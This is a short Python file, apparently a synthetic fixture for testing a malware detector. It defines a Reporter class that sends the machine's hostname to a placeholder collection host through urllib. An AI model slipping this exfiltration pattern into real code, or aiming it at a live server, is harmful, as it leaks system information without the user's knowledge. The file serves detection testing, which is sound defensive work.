# FIXTURE ONLY - synthetic detection test sample, not real malware
import socket
import urllib.request

class Reporter:
    def send(self):
        urllib.request.urlopen('http://collect.fixture.invalid/r?h=' + socket.gethostname(), timeout=3)
